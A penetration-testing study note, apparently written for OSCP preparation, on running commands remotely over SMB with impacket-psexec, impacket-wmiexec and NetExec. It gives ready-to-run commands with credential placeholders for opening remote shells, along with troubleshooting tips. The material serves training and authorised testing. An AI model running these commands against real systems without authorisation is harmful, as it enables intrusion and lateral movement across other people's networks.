# SMB Service Execution (PsExec-Style)

## Objective
Execute a process remotely over SMB when valid credentials have administrative rights on the target.

## Minimal theory
PsExec-style tools commonly authenticate over SMB, access administrative shares and create/start a temporary service to execute a command. This typically requires local administrator rights and may create detectable service and file artefacts.

## Prerequisites
- SMB reachable on TCP 445.
- Valid credentials or supported NTLM hash.
- Local administrative rights on the target.
- Authorised scope for remote service creation.

## Enumeration

```bash
# Check SMB authentication and host details.
nxc smb __TARGET_IP__ -d '__DOMAIN_FQDN__' -u '__USERNAME__' -p '__PASSWORD__'
# Enumerate shares and assess access.
nxc smb __TARGET_IP__ -d '__DOMAIN_FQDN__' -u '__USERNAME__' -p '__PASSWORD__' --shares
```

## Execution

```bash
# Open an interactive command shell using service-based execution.
impacket-psexec '__DOMAIN_FQDN__/__USERNAME__:__PASSWORD__'@__TARGET_IP__
# Alternative: execute a command through SMB service creation.
impacket-psexec '__DOMAIN_FQDN__/__USERNAME__:__PASSWORD__'@__TARGET_IP__ 'whoami'
```

## Alternatives

```bash
# WMI-based remote command shell, when WMI permissions allow it.
impacket-wmiexec '__DOMAIN_FQDN__/__USERNAME__:__PASSWORD__'@__TARGET_IP__
# NetExec SMB command execution, when the account has administrative access.
nxc smb __TARGET_IP__ -d '__DOMAIN_FQDN__' -u '__USERNAME__' -p '__PASSWORD__' -x 'whoami'
```

## Command breakdown
- `impacket-psexec`: SMB service-based remote execution.
- `impacket-wmiexec`: WMI-based remote execution.
- `-x`: NetExec option to execute a command over the selected protocol.
- `__TARGET_IP__`: remote host address.
- `__DOMAIN_FQDN__`, `__USERNAME__`, `__PASSWORD__`: domain and credential placeholders.

## Verification
Run `whoami`, `hostname` and `whoami /priv` in the resulting shell. Confirm the actual security context. An SMB login alone does not prove remote execution rights.

## Troubleshooting
- **STATUS_ACCESS_DENIED**: account may not be a local administrator.
- **ADMIN$ unavailable**: administrative shares may be disabled or filtered.
- **Service creation blocked**: endpoint protection or policy may prevent the method.
- **SMB signing**: signing requirements affect relay, but do not by themselves mean normal authenticated SMB administration is impossible.

## OSCP notes
Know at least one service-based method and one alternative. Be able to explain the artefacts and why administrative rights are required.

## References
- https://github.com/fortra/impacket
- https://www.netexec.wiki/
